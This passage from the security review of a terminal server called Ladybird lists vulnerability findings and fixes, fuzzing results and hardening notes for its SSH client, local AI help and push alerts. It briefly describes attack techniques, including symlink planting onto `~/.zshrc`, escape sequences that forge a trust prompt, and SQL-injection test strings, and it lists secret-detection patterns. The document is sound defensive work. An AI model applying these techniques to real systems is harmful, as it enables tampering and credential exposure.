   doctor), a planted `server.log.old -> ~/.zshrc` received 256 KiB of attacker text, and
   `server.log -> <big file>` truncated it. A home owned by another uid was not detected. Fix
   (`lb-cli/src/doctor.rs`): the log is opened once with `O_NOFOLLOW` and must be a regular file
   owned by the user, only its tail is read, `.old` is unlinked and recreated with `O_EXCL`
   0600; chmod uses `O_NOFOLLOW` + `fchmod`; symlinks are skipped by the checks; a foreign-uid
   home is reported FAIL and nothing is changed; the plan and fix run under `ladybirdd.lock`,
   so a server starting in between keeps its fresh files; temp files of live pids are kept.
   Tests: `doctor::tests::fix_never_follows_symlinks_out_of_home`,
   `doctor::tests::foreign_home_is_refused`.
6. **History secret excludes missed common forms (privacy).** Not caught before:
   `--client-secret x` / `--access-token x` (space-separated), fish `set -gx OPENAI_API_KEY x`,
   `curl -u user:pass` / `--user=` / `-uuser:pass`, Stripe `sk_live_`/`rk_live_`, Hugging Face
   `hf_`. In output, `TOKEN="a b"` was redacted only up to the space, and a PEM private key was
   redacted only on its BEGIN line, so `cat ~/.ssh/id_ed25519` stored the key body. Fix
   (`lb-server/src/history.rs` `DEFAULT_EXCLUDES`): quoted values redacted whole, any flag ending
   in `-password`/`-token`/`-secret`/`-api-key`, new fish/curl/Stripe/HF patterns, PEM blocks
   redacted BEGIN through END (or to the end of the text, plus everything before a lone END
   line). False-positive guards (`docker run -u 1000:1000`, `curl -u admin`, `set -x`,
   `grep -r token`, `export PATH=…`) are in the test:
   `history::tests::default_excludes_cover_common_secret_forms`.

**Low**

7. **Crafted `state.json` / journal pane sizes.** A pane record with `cols`/`rows` 65535 made
   restore build a 65535×65535 grid (about 4×10⁹ cells): the server spun allocating for over a
   minute on every start (verified by reverting the fix). Only the owner can write the home, so
   this is robustness, not an attack. Fix: `PaneRt::new` (pty.rs) and `restore` clamp to the
   `pane.resize` bounds, 2..=1000 × 1..=500. Test: `tests/redteam.rs::restore_clamps_crafted_pane_sizes`.
8. **OSC numbers with a sign in the attach filter.** `str::parse` accepts `+8` and `+110`, so
   `ESC ] +8;;…` passed as an allowed OSC 8 while another terminal may parse the number
   differently. Found by the new `attach_filter` fuzz target (19 inputs, one class, kept in
   `fuzz/corpus/attach_filter/`). Fix: the OSC number must be 1–5 ASCII digits.
9. **Casts were world-readable.** `lb record` created files with the umask (usually 0644)
   though they hold the screen and, with `--input`, what was typed (passwords). Fix: 0600
   (`record.rs`). Test: `tests/record.rs::record_writes_asciicast_v2_and_replays` checks the mode.
10. **History tail clipped before redaction.** Clipping the front of an over-8 KiB output tail
    could cut `API_KEY=` off its value, which was then stored. Now both sides are redacted
    first, then clipped (history.rs `push_filtered`).
11. **MCP `plan_run` had no size cap.** `path=/dev/zero` exhausted `lb mcp`'s memory; inline
    plan text was uncapped. Both are now capped at 1 MiB like `lb plan run`. Test:
    `plan::tests::inline_plans_are_size_capped`.
12. **Redaction let one match swallow the next.** Patterns were applied one after another, so
    an earlier match could eat the key of a later secret (`token= --password hunter2` stored
    `[redacted] hunter2`), and a quote opened by one value hid the next assignment
    (`token=" export AWS_SECRET_ACCESS_KEY="…"`). Found by the new `history_secrets` fuzz target
    (14 inputs, 2 classes, kept in `fuzz/corpus/history_secrets/`). Fix (`history.rs`
    `Cfg::redact`): every pattern is matched against the original text, also from inside its own
    earlier matches, and the spans are merged before replacing (PEM patterns still go first, in
    order). Hostile 8 KiB inputs stay fast (checked in the test). Test:
    `history::tests::default_excludes_cover_common_secret_forms`.
13. (Bug, no security impact.) Plan names of 61–64 characters broke the second run (the `-2`
    suffix exceeded the id limit and left an empty state file). Test:
    `plan::tests::long_plan_names_leave_room_for_a_suffix`.

### Checked and found sound
- **Share scope.** `tests/redteam.rs::share_guests_cannot_reach_out_of_scope_through_any_method`
  calls every `api.list` method plus the unlisted ones (`share.*`, `pane.tap`, `pane.feed`,
  `tcp.*`, `history.*`, `search.scrollback`, `lua.exec`, `server.stop`) as a viewer and as a
  controller scoped to pane A, aimed at pane B by id and by label, and sends a binary input frame
  for B. Only the allowlisted methods answer, no result names B, B receives nothing and the
  server stays up. Label resolution is pinned (no TOCTOU), `presence.set focus` is scope-checked,
  `pane.reveal`/history/scrollback/clipboard events never reach guests, and expiry is checked at
  the handshake, per request, per binary frame and by the 1 s reaper.
- **`pane.feed` / `lb replay` split sequences.** The sanitizer output is a sequence of complete
  allowlisted tokens, so concatenating the outputs of separate calls can't form a new sequence;
  an unterminated string more than 64 KiB long is dropped, its remainder shown as text. The
  `feed_split` and `cast_feed` fuzz targets check exactly this (below).
- **Journal framing.** Lengths are checked against the remaining bytes before slicing (no
  allocation from an untrusted length); serde's recursion limit bounds nesting; replay and the
  restore repairs never panicked under fuzzing.
- **History store.** All user terms reach SQL through `phrase()` (FTS5 phrase, quotes doubled)
  or `like()` (escaped); only fixed column names and an integer limit are formatted into SQL.
  FTS syntax (`NEAR(`, `command:`, `*`, `^`, `x) OR (y`) and `'; DROP TABLE` match literally
  (`history::tests::fts_syntax_in_queries_is_literal`). Regexes are the linear-time `regex`
  crate with a 4 MiB size limit, results are capped, and `history.db*` is 0600.
- **Plans.** Only `toml::from_str` with `deny_unknown_fields` (no TOML built from strings);
  100k-deep nesting errors cleanly; the DAG check is iterative (Kahn); ids, plan names and
  worktree names are sanitized before they become paths, branches or labels; plan ids are
  validated before `plan_status`/`plan_cancel` build a path; `base` goes through
  `rev-parse --verify "<base>^{commit}"`; no shell in any git/gh call; read-only MCP refuses
  every mutating tool before parsing arguments.
- **Web client `/app` (state at the time of review, see below).** Strict CSP
  (`default-src 'none'`, scripts and styles from self only, `wasm-unsafe-eval`, no inline,
  `frame-ancestors 'none'`), `nosniff`, `no-referrer`, COOP/CORP. The token lives in the URL
  fragment and is removed with `history.replaceState`, kept in `sessionStorage`, and sent in
  `Sec-WebSocket-Protocol`, never in a URL. `/ws` accepts a browser `Origin` only when it equals
  `http(s)://<Host>` of the same listener; loopback listeners still refuse rebound `Host`
  names, and network listeners need TLS. The page builds DOM with `textContent` only (no
  `innerHTML`, `eval` or link `href` from pane data), the emulator never answers queries, and
  bracketed paste strips every ESC. Asset paths are an exact-name table (no traversal), and
  `Host` is filtered to hostname characters before it is echoed into CSP or `Location`.

### Residual risks
- **Non-UTF-8 outer terminals.** If the user's own terminal is not in UTF-8 mode, continuation
  bytes 0x80–0x9f of ordinary UTF-8 text are C1 controls there. The filter can't drop them
  without breaking text; use a UTF-8 terminal (or `lb attach` in one).
- **Share guests can tie up resources.** A guest can queue many `wait` calls (one task each) or
  attach repeatedly; a guest's presence name can imitate the owner's name in badges (the role is
  server-assigned). Share only with people you trust that far.
- **Agent prompts that start with `-`** (fixed in 0.6.0). claude and codex take the prompt as a
  positional argument, so a prompt (or `prompt_file` text) beginning with `-` was read as a flag.
  Such a prompt now follows a `--` end-of-options marker; gemini and agy get
  `--prompt-interactive=PROMPT` instead of `-i PROMPT` (`agent.rs` `push_prompt`). Ordinary
  prompts keep the old argv. Checked against the CLIs' parsers (commander, clap, yargs, Go
  `flag`), not by running the real agents here.
- **Plans are code**, like a Makefile: `command`, `env`, `bin`, `cwd` and `prompt_file` (any
  path) come from the plan author. Don't run plans from untrusted repos.
- **MCP read-only mode** is enforced inside `lb mcp` only; an agent holding `LADYBIRD_TOKEN`
  can call the server directly. `plan_status` (read-only) returns stored plans including hook
  commands, task env and prompts.
- **History**: private panes still store commands (only output is skipped) and their screens
  still go to `scrollback/pNN.bin` (0600) for restore; a pane can't be created private, so
  commands typed before `history.private` is set are recorded (the global `history.private`
  setting is the workaround); `mysql -psecret`, `sshpass -p`, `MYSQL_PWD=`, bare AWS secret
  keys and Unicode lookalike names are not matched; untrusted output can forge OSC 133 blocks
  and so fake history entries (rerunning one still needs a user action).
- **doctor**: a narrow check-then-act window remains in the fallback chmod path for files that
  can't be opened; crash-report `panic:` lines are printed unsanitized (our own panic hook
  writes them).
- **Journal / state files** are trusted for content: a crafted file with thousands of panes
  restores thousands of processes. Only the owner can write the home.

### Fuzzing results (lbfuzz, `nice -n 19`, one job, 300 s each)

| Target | What it checks | Execs | Result |
|---|---|---|---|
| `journal` | framing + batch decode + replay + layout repair never panic; offsets in bounds; model round-trips | 44.4M | clean |
| `feed_split` | `pane.feed` with fuzz-chosen chunk cuts, whole and byte by byte: output is UTF-8 without C1/DEL, no OSC/DCS/APC/PM/SOS/RIS/DOCS, and lb_term sees no event, reply or input-mode change | 3.2M | clean |
| `cast_feed` | asciicast text through the replay pipeline, same oracle | 3.9M | clean |
| `attach_filter` | chunking invariance; no C1 in any form, no DOCS, only allowlisted OSC numbers/DCS/kitty APC; lb_term sees only bell and prompt marks | 4.9M | 19 inputs, 1 class (finding 8), fixed |
| `attach_filter` (after the fix) | same | 3.5M | clean |
| `history_secrets` | a secret in 9 promised forms (GitHub, Anthropic, AWS key id, `*_TOKEN=`, quoted `export`, `--password`, `Authorization: Bearer`, URL credentials, PEM) planted in fuzzed text is never stored, in command or output | 2.4M | 14 inputs, 2 classes (finding 12), fixed |
| `history_secrets` (after the fix) | same | 5.4M | clean |
| `plan_toml` (lb-cli test) | parse + validate never panic; accepted plans are DAGs with dependencies in earlier levels; names safe as paths, branches and labels | 80.6M | clean (most mutants stop at TOML parsing) |

Commands: `nice -n 19 ./target/release/lbfuzz <target> --secs 300`; plan:
`LB_FUZZ_SECS=300 nice -n 19 cargo test -p lb_cli --release --bin lb plan_fuzz_long -- --ignored`.
Every saved input replays in `fuzz/tests/corpus.rs` (plan: `plan_fuzz_corpus_and_smoke`).

## Fuzzing
The fuzzer needs only stable Rust, no nightly toolchain and no libFuzzer. `fuzz/` (crate `lb_fuzz`) has:
- **20 targets**: 10 in `fuzz/src/targets.rs` (`proto_frame`, `proto_json`, `term_feed`,
  `snapshot`, `graphics`, `kitty_keys`, `links`, `lua_config`, `upload_name`, `http_head`), `cold` in
  `fuzz/src/scrollback.rs`, 5 from the v0.4.0 red-team pass in `fuzz/src/redteam.rs` (`journal`,
  `feed_split`, `cast_feed`, `attach_filter`, `history_secrets`; see "Red team v0.4.0") and 4 in
  `fuzz/src/v6.rs` (`bidi_rows`, `runbook`, `ssh_config`, `key_file`). The plan TOML/DAG target lives in
  lb-cli (`src/fuzz_targets.rs`), which has no library target.
  - `term_feed` is **differential**. lb_term's forked vte parser, its bulk-print fast path and its
    OSC pre-scan must leave exactly the grid, cursor, pending wrap, saved cursor, modes and
    sync-update state that stock `alacritty_terminal` + upstream `vte` leave, for any size and
    chunking.
  - `snapshot` (strict since v0.7.0): a terminal fed a snapshot must equal the one it was taken of
    in every cell, cursor, saved cursor, mode, stack, image and line of history, give the same
    snapshot again, and stay equal after more output.
  - `cold` (`fuzz/src/scrollback.rs`) runs the same output, resizes, scrolling, folds, selections,
    searches and snapshots on two terminals, one compressing its scrollback at random moments and
    one never, and compares them after every operation.
  - The other targets check no-panic plus the invariants listed above.
- **`lbfuzz`**, a stable mutation fuzzer: dictionary of escape sequences, JSON and HTTP fragments,
  splices, repeats, truncation. It has no coverage feedback. A panic is minimised and saved as
  `fuzz/corpus/<target>/crash-*`. Usage:
  `nice -n 19 cargo run --release -p lb_fuzz --bin lbfuzz -- <target|all> --secs N`, or
  `--replay FILE…` to see the panic.
- **Regression corpora** live in `fuzz/corpus/<target>/` (seeds plus fixed crashes).
  `fuzz/tests/corpus.rs` replays them on every `cargo test`.
- **Known open findings** go in `fuzz/known/<target>/` (not replayed). There are none: the 14
  snapshot repros parked there by v0.3.0 and v0.6.0 are fixed since v0.7.0 and replay in
  `fuzz/corpus/snapshot/`.
- Proptests: `fuzz/tests/prop_input.rs` (keyboard incl. kitty flags, modifyOtherKeys, mouse,
  focus, paste).

Results for v0.2.0, two rounds of 150 to 180 s per target: no crashes in the parser, protocol, HTTP,
keyboard, links, Lua or upload targets (about 3×10⁸ executions), and no divergence of `term_feed` from
stock alacritty. `snapshot` found the title bug (fixed) and gaps after ICH and reverse-index wraps, without
security impact; those are fixed since v0.3.0.

A snapshot may start with a part that patches the terminal directly (`OSC 7711 ; snap=1`, see
ARCHITECTURE.md "Snapshots"). Only `Terminal::feed_snapshot` reads it, which is only used for bytes
that come from a server's own `pane.attach` or its own scrollback files. In program output it does
nothing, `lb attach` drops it, and `session.import` and tree imports strip every OSC. Its decoder
clamps every number, refuses more than 64 MiB and is tested with each byte damaged.

## Local AI (`lb ask`, `lb explain`, "Explain last failure"; v0.5)

Optional help from a language model running on this machine (ollama or any
OpenAI-compatible server). Code: `crates/lb-ai` (client), `lb-server/src/ai.rs`
(`ai.context`), `lb-cli/src/ask.rs`, the GUI overlay.

- **Off by default.** Nothing is sent unless `ai = { enabled = true }` is set
  (`enabled` must be a literal `true`). With it off the palette entry is hidden and
  `lb ask` / `lb explain` refuse; `--dry-run` still shows what would be sent.
- **Loopback only.** The endpoint must be `127.0.0.0/8`, `::1` or `localhost`, and every
  address `localhost` resolves to must be loopback (a hosts-file entry cannot redirect
  it). Anything else needs `ai.allow_remote = true`, which sends terminal output over
  plain HTTP to that host: use it only for a machine you trust on a network you trust.
  Only `http://` is spoken: no TLS, no proxy variables, no redirects, no cookies or auth
  headers; user info in the URL is refused.
- **Who picks the endpoint.** `lb` reads `ai` from the local server's config; with
  `--server` (a remote ladybirdd) it evaluates the local `init.lua` instead, and the GUI
  uses the local server's settings, so a remote server can never choose where this
  machine sends text. The remote server still supplies (and redacts) its own block.
- **What is sent.** One command block: its command line, exit code, cwd and the last
  `max_context_lines` (200, at most 2000) lines / 64 KiB of its output, plus the question.
  `lb ask --no-context` sends only the question. `--dry-run` prints the exact messages
  (system and user) and the endpoint, and sends nothing; every real request first prints
  a one-line summary (model, host, pane, block, line count, secrets redacted) on stderr.
- **Redaction.** The server runs the command, output and question through the history
  secret patterns (`history.rs` `DEFAULT_EXCLUDES` plus your `history.exclude`) before
  they leave `ai.context`. Like history, it is pattern-based: a secret in an unusual format
  can get through, so look at `--dry-run` when in doubt.
- **Refusals.** `ai.context` refuses panes marked `history.private` (and every pane when
  `history.private = true`) before reading any text, and refuses commands typed with a
  leading space (the shell convention for "keep this out of history").
- **The answer is untrusted.** The terminal output may contain prompt-injection text, and
  the model may be wrong or hostile. Every chunk of the answer is stripped of C0/C1
  control characters (ESC, CSI, OSC, BEL, CR, DEL) and bidi overrides before it is
  printed or drawn, so it cannot drive the terminal, set the clipboard (OSC 52) or spoof
  text. Nothing is executed: the window's *Paste command* pastes the first command
  of the first shell code block as one line with no newline, so it waits at the prompt
  for you to read and press Enter. The answer is capped at 64 KiB and each read gives up
  after `ai.timeout_s` (60 s) of silence.
- **No agent access.** There is no MCP tool for this; agents already have the terminal.
- Not covered: the model server itself (ollama listens on 127.0.0.1 with no auth, so any
  local process can use it, as before), and what the model server logs.

## Native SSH (`lb ssh`, SSH domains; v0.5)

`lb ssh HOST`, native `lb connect ssh` and the GUI's "New tab on host…" use an SSH client
built in (russh 0.66, ring backend, pure Rust: `lb-remote/src/native.rs`), so nothing but
sshd is needed on the host. `lb connect ssh --openssh` (or `$LADYBIRD_SSH`) keeps the old
OpenSSH control-master path described above.

- **Host keys are strict** (`lb-remote/src/known_hosts.rs`). The key is checked against the
  host's `UserKnownHostsFile` (default `~/.ssh/known_hosts`, `known_hosts2`): plain, `[host]:port`,
  wildcard, negated and hashed (`|1|`) entries.
  - A recorded key of the same type with different bytes is refused with "REMOTE HOST KEY
    CHANGED", file and line. The CLI has no override; the fix is `ssh-keygen -R`. (v0.6) The
    GUI shows the warning in its SSH prompt overlay with **Refuse** as the primary, focused
    button (Enter and Escape refuse). "Replace the recorded key…" only opens a second step that
    needs the host entry (`host` or `[host]:port`) typed exactly; then the old lines of that key
    type for that host are removed (the file is kept as `known_hosts.old` first, `@revoked` and
    `@cert-authority` lines are never touched) and the new key is recorded. A refused key is not
    asked about again until the GUI restarts. A `@revoked` key is refused. If any line has a
    different key of the same type, that wins over a matching line elsewhere.
  - (v0.7) The server is asked for the key types on record first. Before, Ed25519 always came
    first: a host recorded with only an ECDSA or RSA key showed up as unknown, and a changed key
    of the recorded type looked like a new host instead of a changed one. RSA host keys count
    only with SHA-2 signatures; `ssh-rsa` (SHA-1) is no longer offered.
  - An unknown key is never accepted silently. The CLI shows the algorithm and `SHA256:`
    fingerprint on `/dev/tty` and needs the word `yes` typed (stdin and pipes are never read for
    it). Without a terminal the connection fails with the fingerprint. The GUI shows the same
    text in its SSH prompt overlay (`NetEvent::HostKey`, once per server and key; Cancel is
    focused, so Enter alone never trusts) and retries after "Trust this key". Only then is a line appended to the first known_hosts file (0600, its
    directory 0700). `StrictHostKeyChecking no`/`accept-new` in `~/.ssh/config` are ignored.
  - Host certificates (`@cert-authority`) are not supported: such a host is refused, not trusted.
  - With ProxyJump (v0.6: any number of hops, at most 8, loops refused), every hop and the
    target are each verified and authenticated on their own. Each key is looked up under its
    own name, and the prompt names the hop in front of it.
- **Auth**: ssh-agent keys (`$SSH_AUTH_SOCK`; filtered by `IdentitiesOnly`), then
  `IdentityFile`s (default `id_ed25519`, `id_ecdsa`, `id_rsa`). An encrypted key without the
  agent is asked for: on `/dev/tty` with echo off in the CLI, and (v0.6) in the GUI's SSH prompt
  overlay, a masked field (dots only, IME preedit hidden, never copied; the typed text travels
  as `model::Secret`, whose `Debug` hides it and which is wiped on drop). Three tries, as ssh.
  The unlocked key is kept in memory for the process (`KeyCache`) so a reconnect does not ask
  again; it is never written anywhere. The passphrase string is zeroized after the decrypt.
  No password or keyboard-interactive auth.
- **Agent forwarding (v0.6) is opt-in**: `lb ssh -A`, or `forward_agent` in a servers.json
  entry (`lb connect ssh -A`). `ForwardAgent yes` in `~/.ssh/config` alone only prints a note.
  It is requested on the target only, never on jump hosts. Without it, agent channels from the
  server are refused. With it, anyone with root on the host can use your agent's keys while you
  are connected (the usual ssh caveat). In bootstrap mode a session channel keeps the forwarded
  socket alive and `<remote LADYBIRD_HOME>/ssh-agent.sock` (directory made with umask 077) links
  to it. (v0.7) The remote ladybirdd gives that link to every pane it starts, not only to tabs
  opened by the client that forwards: with `-A`, all programs in panes started there can ask your
  agent for signatures while you are connected. That is no more than before for that user (any of
  their processes could open the link), but it is now the default for new panes. Only a symlink
  is used, and one that leads nowhere does not replace an agent the server already had.
- **Port forwards (v0.6)**: `-L` listens on loopback unless a bind address is given; `-R` asks
  the server to listen on its loopback (`127.0.0.1`) unless one is given. A `forwarded-tcpip`
  channel from the server is accepted only when it matches a remote forward we requested;
  `direct-tcpip` channels from the server are always refused.
- **Never requested**: X11. `ForwardX11 yes` only prints a note. Every other channel the
  *server* tries to open towards us is rejected (session, direct TCP/streamlocal, forwarded
  streamlocal, and agent/forwarded TCP unless asked for, above). The loopback test
  `identity_file_auth_and_exec` checks that the server's attempts all fail (russh's defaults
  would accept them).
- **Nothing secret is logged or printed.** Errors name key files and fingerprints. Private keys
  stay in memory only for the signature. Passphrases go straight to the decrypt call. Tokens
  are not involved: the remote Unix socket needs none.
- **Remote socket**: reached over a `direct-streamlocal` channel to the remote
  `ladybird.sock` (0600, peer-uid checked by ladybirdd). Locally the stream is one end of a
  socketpair inside the client process, so there is no forwarded socket file for other local
  users to reach.
- **Installing `ladybirdd` remotely** (`--install`, or the confirm in the CLI/GUI) never
  downloads anything. It uses `ladybird-<this version>-<arch>-linux.tar.gz` from
  `$LADYBIRD_DIST`, a `dist/` next to the binary, `./dist`, `$LADYBIRD_HOME/dist` or
  `~/.cache/ladybird/dist`, and only with its `.sha256` file present and matching. The upload
  is checked again on the host (`sha256sum`/`shasum`/`openssl`) before `tar` runs, then
  `bin/ladybirdd` and `bin/lb` are copied into `~/.local/bin`. The script interpolates only the
  hex hash and our fixed tarball name. The CLI asks first unless `--install --yes` is given.
- **Plain mode** (`--plain`): a remote PTY shell with no Ladybird server. It is labelled as not
  persistent (banner, GUI tab label `plain-ssh:HOST`) and ends on disconnect.
- **Reconnect**: the CLI redials a dropped session with backoff (250 ms doubling to 8 s, 5 tries
  per open) and attaches the same pane again. The GUI uses its connection loop's backoff (100 ms
  to 5 s). Host key, auth and missing-server errors are never retried by the CLI. (v0.7) The GUI
  waits after a refused login or an open host key question (until it is answered, the server is
  asked for again, or 60 s) instead of trying every 5 s, which fed sshd's PerSourcePenalties; a
  passphrase question that was skipped is not repeated by those attempts.
- **Predictive echo (v0.7)** draws typed characters before the server confirms them. It shows
  nothing until the server has echoed a character since the last Enter, control key or unexpected
  output, so input to a prompt without echo (or with `*`) is not drawn; lines that read like a
  password prompt are skipped entirely. The remaining case, as in mosh: a program that turns echo
  off without printing anything, right after echoing; what is typed next can be visible for up to
  one timeout (0.4 to 3 s). Typed characters are held in memory only while unconfirmed and are
  never logged, copied or written to the scrollback.
- `ProxyCommand` is refused rather than ignored, so a connection cannot silently bypass a proxy
  the user configured.
- Tests: loopback only. An in-process russh server (`lb_remote::testing`) uses keys generated
  per run, the agent tests use russh's in-process agent, and the tests never touch the user's
  `~/.ssh` or agent (`SSH_AUTH_SOCK` is removed for child processes, `Agent::Off` in-process).
  (v0.7) `openssh_tests.rs` runs the client against the machine's own `sshd`, started unprivileged
  on 127.0.0.1 and a random port with a generated config, host keys, client keys and
  `AuthorizedKeysFile` in a temp directory, key-only auth, no user rc files, and `HOME` pointed at
  that directory. It is stopped by pid, also after a panic or when the test runner is killed, and
  the tests skip where there is no sshd. The system's Remote Login is never touched.
- Not covered: GSSAPI/Kerberos, FIDO/sk keys through files (agent-held ones work), host
  certificates, `Match exec`, post-quantum key exchange (`mlkem768x25519`, `sntrup761x25519`).

## Review for v0.7

Read again: socket and file permissions, tokens, `Origin` and `Host` checks, share scopes, MCP tools,
OSC 8, 52 and 7711, image files, `lb open`, uploads, the Lua trust store, `tcp.forward`, TLS files.

Found and fixed. Each was seen in the real 0.6.0 build (the pane share: in the v0.7 tree, it was new) and
has a test now:

- **High: the runbook trust prompt could be forged.** `lb runbook` printed the file raw, so
  `ESC[1A ESC[2K` in it could erase the line with the real command before you answered. Control
  characters are now shown as text, and bidi overrides as `<U+202E>`, also in `lb review` and the
  review overlay (`runbooks.rs::the_review_cannot_be_forged_by_the_file`).
- **Medium: a pane share outlived the pane.** With undoable closes, a guest could type into a closed
  pane until the undo time was over (`share.rs::a_guest_cannot_type_into_a_closed_pane`).
- **Low: `lb open --browser` put the owner token in the query of the link**, where proxies and logs see
  it. It is in the fragment now, which browsers do not send.
- **Low: a label like `p7`**, which a program can set through OSC 7711, could be mistaken for a pane id.
  Such labels are refused.
- **Low: `server.log` and `ladybirdd.lock` were created 0644** (inside a 0700 directory).

Share expiry follows two clocks, and whichever is over first ends the share: the computer's clock, and
the time since the computer started, which nobody can set and which goes on in sleep
(`shareclock.rs`). What is left on the second one is saved in `shares.json` when shares change, every
five minutes and at the stop, so since 0.7.1 it also holds from one server to the next. After a restart
of the computer with its clock behind the last time seen, shares that end are refused until the clock
is right. What remains cannot be noticed offline: a clock set back while the computer is off, by less
than the time it was off, hides that much time. After a crash or power loss it can also hide the up to
five minutes since the last save.

### Fleets (docs/fleet.md)

- `fleet.*` starts programs and changes repositories, so it needs the owner token; share tokens get
  `forbidden` (`tests/fleets.rs::methods_are_listed_and_owner_only`).
- **The check runs code that agents wrote, with your privileges** and outside any sandbox the agent's
  program has. That is the same as running `cargo test` in the worktree yourself. Without `--check`
  nothing in a worktree is run.
- An agent can write to the repository's `.git/config`. If that gains something that runs programs
  (filters, fsmonitor, hooks path) after the fleet started, `compare`, `diff` and `pick` refuse until you have
  looked at it. `lb review` refuses such a repository always.
- Paths, commit subjects, reasons and check output come from agents: `lb fleet` and the panel show them
  without control characters.
- The window treats a remote server's answers as data. A path from there is only shown or sent back, never
  opened here; names lose control and bidi characters; ids that are not plain words are dropped; a message
  goes only to a pane of the same server. Commands to undo or recover something are built on this side: from
  the server come only the repository and the attempt as quoted words, and a commit id if it is hexadecimal
  (`review/tests.rs::a_hostile_server_changes_nothing_here`, `app/fleet.rs::commands_hold_nothing_a_server_made_up`).
- `fleet.diff` takes only paths inside the worktree and answers with 8 MiB at most.
- Worktrees come from lb's own records only, as for `lb agent finish`. A worktree root that goes through a
  symlink in the repository is refused.

## Review for v0.8

- **Older private key files** (`lb-remote/src/keyfile.rs`): encrypted PEM and PKCS#8 files are now read.
  MD5, SHA-1 and triple DES are used only to open such a file, because its format asks for them, never
  on the network. The file is the user's own, but the parser is a fuzz target (`key_file`) and gives an
  error for anything it does not know. These formats protect a passphrase badly compared with
  OpenSSH's own (PEM derives the key with a single round of MD5): `ssh-keygen -p -f KEY` converts a file.
- **A closed pane's text stayed on the disk.** When a pane was closed while its scrollback was being
  saved, the file could be written again after it was deleted, and stayed until the next start of the
  server. Fixed, with a test.
- **A changed clock** no longer ends a plan's task early or keeps it past its time limit, and the time a
  fleet attempt worked is right. Tested by moving the clock of one process
  (`crates/lb-server/tests/fixtures/clock.c`).

## Review for v0.9

### Copies of the state

New in 0.9: `backups/<version>/` in the Ladybird home (docs/sessions.md, "Several versions on one home").
A copy has `state.json`, `state.json.prev` and the journal (names, folders, titles and commands of the panes), the
saved text of the panes, and the fleets with their prompts. The command history, tokens, keys, logs and
uploads are not in it. What you remove on purpose is removed there too:

| What you do | Saved text in the home | Saved text in all copies |
|---|---|---|
| Close a pane, tab or session | deleted at once | deleted at once |
| Close it with an undo (the GUI) | deleted when the undo is over, or the server stops | the same |
| Clear the scrollback (⌘K, `pane.clear`) | deleted at once; if it was just being saved, replaced at the next save | deleted at once |
| A program clears it (`clear`, `CSI 3 J`, a reset) | replaced at the next save, seconds later | deleted at that save |
| `lb history` deletion | not affected: the history is another file | the history is in no copy |

There is no setting that turns the saving of scrollback off, so there is none for the copies to follow. A pane with
private history has its screen saved, and copied, like any other.

What remains, and for how long:

- Names, folders, titles, commands and fleet prompts of what was closed stay in the copies. The one of the
  version in use is replaced each time its server stops. The others (four at most) are deleted 14 days after they were
  made; a running server looks at its start and every six hours. If no server runs, nothing is deleted.
- If the server is killed while a closed pane can still be brought back, the next start deletes the text from the home,
  from the copy of its own version and from one it makes at that start. The other copies keep it until their 14 days are over.
- What was closed or cleared with a version before 0.9 stays in the copies made earlier for up to 14 days: that version does
  not know them, and the next one cannot tell what was closed from what was lost. The same is true for a state
  that was damaged or comes from a newer format.
- After `--no-restore` pane numbers start again. Closing or clearing a pane then also deletes the text of an
  earlier pane with that number from the copies.
- Deleting a file does not wipe the disk. System backups such as Time Machine are not told to leave the Ladybird
  home out, neither these copies nor the rest of it.

To delete all copies at any time: remove the `backups` folder. Nothing needs it.

Copies are private like the originals: folders 0700, files 0600, also when the original was not. `lb doctor`
checks them and `lb doctor --fix` repairs them. Tests: `lb-server/tests/backups.rs`, `backup.rs`,
`doctor_tests.rs::copies_of_the_state_are_as_private_as_the_state`.

### Fleets

`lb fleet clean` counted a file as taken when it was part of a pick with conflicts, even if you left it out of the commit
or kept your own version, and could then remove its branch without `--force`. (Found in review, never released.)
Now only what the commit really contains counts.

## Review for v2.0

### Replacing the server while programs run (`server.restart`)

How it works: docs/ARCHITECTURE.md, "Replacing the server while programs run".

- **Who may ask.** The owner: a program of the user on the Unix socket, or a client with the owner's token. Share
  tokens are refused, whatever their role. Who may ask could always start any program (`run`), so this is no new
  power. A script in `init.lua` cannot ask.
- **Which file.** A whole path to a regular, executable file of the user or of root that is not writable by everybody. It has
  to call itself `ladybirdd` and must not be older than the running one, because an older version may have holes that this one
  closed. Right before it is executed, device, inode, size and time are compared with those of the file that was tried.
  These checks are there for mistakes. They are no wall against somebody who already runs programs as the user.
- **What goes over.** The document has everything that the server knows: the text of all terminals, what was typed and not
  read yet, the token, and the key of the TLS certificate. It never has a file name (`memfd_create`; on macOS `shm_open` with mode 0600, unlinked
  before anything is written into it), so nothing of it reaches a disk or a backup, and it is gone with the last program that holds it. The trial
  gets a document of its own as its standard input.
- **Descriptors.** Before the new program is executed, all descriptors are set to be closed, but for the terminals, the listening
  sockets, the lock, clients on the Unix socket, the document and the guard's pipe. The new program marks these again
  before it starts anything, so no program in a pane gets one. No other program is started in between.
- **The guard** is a copy of the server's process with the same rights. It lives until the new program answers, for a tenth of a second as a
  rule and for half a minute at most, reads nothing and opens nothing.
- **The variable** `LADYBIRDD_HANDOVER` has three numbers and no secret, and is removed at once, so that panes do not
  inherit it. Set by hand, it makes `ladybirdd` end with an error, unless one of its descriptors happens to be such a document.
- **The token stays the same**, so that windows, browsers and scripts go on. To get a new one, stop the server and start it.

Tests: `lb-server/tests/handover.rs`, `handover_state.rs`, and `share.rs` for guests.

## Review for v2.4

### Alerts on a phone (`push.*`, docs/web.md "Alerts on the phone")
- **Off until the owner ticks it on a device.** Without a device there is no key, no file, no connection and no wake-up.
- **Who may.** The methods `push.*` are for the owner. Share guests get `unauthorized`, like for every method that is not on their list
  (share.rs `scoped_method`).
- **Where it connects to.** An address comes from a page, so it is an input like any other. The server sends only over https, on port
  443, to hosts under `push.apple.com`, `push.services.mozilla.com` and `notify.windows.com` and to `fcm.googleapis.com`
  (push/post.rs `service`). It follows no redirect. So nobody can make it talk to a computer in your network. The certificate has to be
  valid for that name by the system's list.
- **What it says.** The head of a request has the address, how long to keep the message (30 minutes) and a signature made for that service
  alone, good for 12 hours. Its contact is the address of this project, never yours. The body is encrypted with a new key for each
  message (RFC 8291, `ring`) and filled up to 1,024 bytes, so its length says nothing. Names and questions are
  cut, and lose their control characters.
- **What stays.** `push.json` (0600) has the private key of the server and the addresses and keys of the browsers. Whoever reads it
  could send false alerts to these devices, and read none. `push.status` and `lb alerts` never show an address or a key.
- **A false alert** can only show text and open the page's own address at a pane. It answers nothing.
- **TLS 1.2** is allowed for these connections only. Ladybird's own port and its clients stay at 1.3.

## Dependencies
- (v2.4) No new crates. `rustls` has its `tls12` feature on, for the services that carry alerts.
